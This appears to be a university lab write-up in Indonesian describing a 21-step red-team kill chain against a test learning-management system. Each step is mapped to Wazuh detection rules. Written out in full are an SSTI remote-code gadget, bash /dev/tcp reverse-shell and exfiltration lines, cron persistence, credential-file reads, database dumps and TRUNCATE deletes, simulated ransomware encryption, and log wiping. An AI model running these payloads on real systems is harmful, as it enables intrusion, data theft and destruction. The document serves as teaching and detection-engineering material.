# 03 — Red Team: Cyber Kill Chain (21 Langkah)

Serangan dijalankan dari **Kali `10.10.0.5`** terhadap **LMS "Universitas XYZ"** (web `192.168.43.159` / host-only `10.10.0.10`), lalu pivot ke **DB-VM `10.10.0.3`** (`skylearn_corp`).

Urutan 21 langkah di bawah **disinkronkan satu-per-satu** dengan 21 rule deteksi Wazuh di [04-blueteam-deteksi.md](04-blueteam-deteksi.md) dan matriks total di [05-blueteam-respons.md](05-blueteam-respons.md). Tiga celah akar yang dirangkai: **CWE-200** (information disclosure), **CWE-285** (Broken Access Control), dan **CVE-2019-8341** / **CWE-1336** (SSTI Jinja2, OWASP A03:2021).

> ⚠️ Lab terkontrol & terisolasi. Semua IP, kredensial, dan data bersifat sintetis untuk edukasi.

---

## Ringkasan Fase

| Fase | Langkah | Fokus |
|------|---------|-------|
| 1 — Reconnaissance | 01–06 | Scanning + information disclosure |
| 3 — Delivery | 07 | Initial Access pakai kredensial bocor |
| 4A — BAC | 08 | Mass assignment / role escalation |
| 4B — SSTI/RCE | 09–10 | SSTI Jinja2 → reverse shell |
| 5 — Installation | 11–13 | Post-exploit recon, credential harvest, persistence |
| 6 — Lateral Movement | 14–15 | Dump MariaDB + PostgreSQL |
| 7 — Actions on Objectives | 16–21 | Staging, ransomware, exfil, destruction, ransom note, anti-forensics |

---

## Fase 1 — Reconnaissance (Langkah 01–06)

### 01. Port Scanning — Nmap
```bash
nmap -sV -sC 192.168.43.159
```
Menemukan service web (Nginx/Werkzeug) + port terbuka.

### 02. Technology Fingerprinting — WhatWeb
```bash
whatweb -v http://192.168.43.159
```

### 03. Web Vulnerability Scanning — Nikto
```bash
nikto -h http://192.168.43.159
```

### 04. Directory Brute-Force — Gobuster
```bash
gobuster dir -u http://192.168.43.159 -w /usr/share/wordlists/dirb/common.txt
```

### 05. API Endpoint Enumeration — ffuf
```bash
ffuf -u http://192.168.43.159/api/method/lms.lms.api.FUZZ -w lms_methods.txt
```

### 06. Information Disclosure — `get_lms_settings` *(CWE-200)*
```bash
curl -s http://192.168.43.159/api/method/lms.lms.api.get_lms_settings
```
Endpoint ini `allow_guest` dan membocorkan **format akun mahasiswa + default password** — bahan untuk Initial Access.

---

## Fase 3 — Delivery (Langkah 07)

### 07. Initial Access — login akun mahasiswa (kredensial bocor)
```bash
curl -c cookies.txt -H "Content-Type: application/json" \
  -d '{"usr":"adi.munawir231027@student.univ-xyz.ac.id","pwd":"Mahasiswa123!"}' \
  http://192.168.43.159/api/method/login
```
Kredensial default dari Fase 1 dipakai untuk masuk sebagai mahasiswa → **korelasi get_lms_settings + login berhasil** memicu alert attack-chain.

---

## Fase 4A — Broken Access Control (Langkah 08)

### 08. Mass Assignment / Role Escalation *(CWE-285)*
```js
fetch("http://192.168.43.159/api/method/lms.lms.api.update_profile_settings", {
  method: "POST",
  body: '{"settings":"{\\"roles\\":[\\"Instructor\\"]}"}'
})
```
Endpoint menerima field `roles` tanpa whitelist → akun mahasiswa naik jadi **Instructor**. (ModSecurity rule 10701/10702 menandai penyisipan field ini.)

---

## Fase 4B — SSTI & RCE (Langkah 09–10)

### 09. Server-Side Template Injection — Jinja2 *(CVE-2019-8341 / CWE-1336 · OWASP A03:2021)*
PoC aritmetika pada fitur **Generate PDF Laporan Akademik** (dan widget preview):
```bash
curl -s -X POST http://10.10.0.10/api/method/lms.api.course_search_preview \
  --data-urlencode "query={{7*7}}"      # → 49  ✅ Jinja2 unsandboxed
```
Gadget RCE lewat Python class hierarchy (command di-base64 agar aman dari quote/pipe):
```jinja
{% set x=self._TemplateReference__context.cycler.__init__.__globals__.os %}
{{ ''.__class__.__mro__[1].__subclasses__()[513](
     ['bash','-c','echo <CMD_B64>|base64 -d|bash'],
     stdout=-1,stderr=-1).communicate()[0] }}
```
Index `subprocess.Popen` dicari dinamis (fallback **513**).

### 10. Reverse Shell & RCE
```bash
# listener di Kali
nc -lvnp 4444
# payload via SSTI
bash -i >& /dev/tcp/10.10.0.5/4444 0>&1
```
Shell interaktif sebagai user `frappe` di container `lms-frappe-1`.

---

## Fase 5 — Installation (Langkah 11–13)

### 11. Post-Exploitation System Enumeration
```bash
whoami; id; hostname; uname -a; ip a; ss -tlnp
```

### 12. Credential Harvesting — `site_config.json` *(CWE-312)*
```bash
cat ~/frappe-bench/sites/lms.localhost/site_config.json
```
Memperoleh kredensial **MariaDB**, **PostgreSQL (`skylearn_app` / `SkyL3arn@ppP4ss`)**, dan **`enc_key`** (dekripsi pgcrypto).

### 13. Persistence via Crontab
```bash
(crontab -l 2>/dev/null; \
 echo '* * * * * bash -i >& /dev/tcp/10.10.0.5/4444 0>&1') | crontab -
```

---

## Fase 6 — Lateral Movement (Langkah 14–15)

### 14. MariaDB Enumeration & Credential Dump (`tabUser` / `__Auth`)
```bash
mysql -h mariadb -u _52200cc50a88a5e9 -p<db_pass> _52200cc50a88a5e9 \
  -e "SHOW TABLES; SELECT name,email FROM tabUser; SELECT * FROM __Auth;"
```

### 15. Lateral Movement & Dump PostgreSQL SkyLearn (`10.10.0.3`) *(CWE-284)*
```bash
PGPASSWORD='SkyL3arn@ppP4ss' psql -h 10.10.0.3 -U skylearn_app -d skylearn_corp -c '\dt'
pg_dump -h 10.10.0.3 -U skylearn_app skylearn_corp > /tmp/loot_skylearn_full.sql
```
Dekripsi kolom pgcrypto dengan `enc_key` dari Langkah 12:
```sql
SELECT nim, nama_lengkap, program_studi, email FROM mahasiswa LIMIT 5;
```
> Koneksi ini satu-satunya yang diizinkan `pg_hba.conf`/UFW DB-VM (hanya dari `10.10.0.10`). Upaya `psql` langsung dari Kali ditolak.

---

## Fase 7 — Actions on Objectives (Langkah 16–21)

### 16. Data Staging & Archiving di `/tmp`
```bash
tar czf /tmp/loot_all.tar.gz -C /tmp \
  loot_mariadb.txt loot_skylearn_full.sql loot_mahasiswa.csv loot_nilai.csv
```

### 17. Simulasi Ransomware — enkripsi OpenSSL AES-256
```bash
openssl enc -aes-256-cbc -salt -pbkdf2 \
  -in /tmp/loot_all.tar.gz -out /tmp/loot_encrypted.bin -pass pass:<key>
```

### 18. Data Exfiltration — kirim data terenkripsi (port 5555)
```bash
cat /tmp/loot_encrypted.bin > /dev/tcp/10.10.0.5/5555
```
> `nc` tidak tersedia di container → eksfiltrasi living-off-the-land lewat `/dev/tcp` bash builtin.

### 19. Database Destruction — TRUNCATE & DELETE *(Impact)*
```sql
-- PostgreSQL (DB-VM)
TRUNCATE mahasiswa, nilai_akademik, dosen CASCADE;
-- MariaDB (LMS)
DELETE FROM tabUser WHERE name != 'Administrator';
```
Inilah akar gangguan pukul **14:05 WIB**: mahasiswa tak bisa login + data akademik hilang.

### 20. Pembuatan Ransom Note
```bash
cat > /tmp/RANSOM_NOTE.txt <<'EOF'
YOUR DATA HAS BEEN ENCRYPTED
... (demand pembayaran — SIMULASI) ...
EOF
```

### 21. Anti-Forensics / Cover Tracks
```bash
history -c; export HISTFILE=/dev/null
> ~/frappe-bench/logs/worker.log
rm -f /tmp/loot_*
crontab -r
```
> Meski jejak lokal dihapus, perintahnya sudah lebih dulu dikirim real-time ke Wazuh (rule 100706).

---

## Peta Langkah → Rule Wazuh

| Langkah | Rule | | Langkah | Rule |
|---------|------|---|---------|------|
| 01 Nmap | 100109 | | 12 Cred harvest | 100502 |
| 02 WhatWeb | 100103 | | 13 Crontab | 100503 |
| 03 Nikto | 100104 | | 14 MariaDB dump | 100601 |
| 04 Gobuster | 100105 | | 15 PostgreSQL dump | 100602 |
| 05 ffuf | 100106 | | 16 Staging | 100701 |
| 06 Info disclosure | 100107 | | 17 Ransomware | 100702 |
| 07 Initial Access | 100202 | | 18 Exfil 5555 | 100703 |
| 08 BAC | 100301 | | 19 DB destruction | 100704 |
| 09 SSTI | 100401 | | 20 Ransom note | 100705 |
| 10 Reverse shell | 100402 | | 21 Anti-forensics | 100706 |
| 11 Post-exploit recon | 100501 | | | |

Detail tiap deteksi: **[04-blueteam-deteksi.md](04-blueteam-deteksi.md)**.

---

## Script Otomasi

| Script | Isi |
|--------|-----|
| [`attack/attack_kelompok11.sh`](../attack/attack_kelompok11.sh) | Kill chain SSTI otomatis (helper `ssti_exec` base64) |
| [`attack/attack_kelompok11_v2.sh`](../attack/attack_kelompok11_v2.sh) | Revisi payload |
| [`attack/serangan2_kali.sh`](../attack/serangan2_kali.sh) | Serangan 2 (info disclosure + BAC + upload RCE) dari Kali |
| [`attack/attack-simulation.sh`](../attack/attack-simulation.sh) | Simulasi ringkas demo |
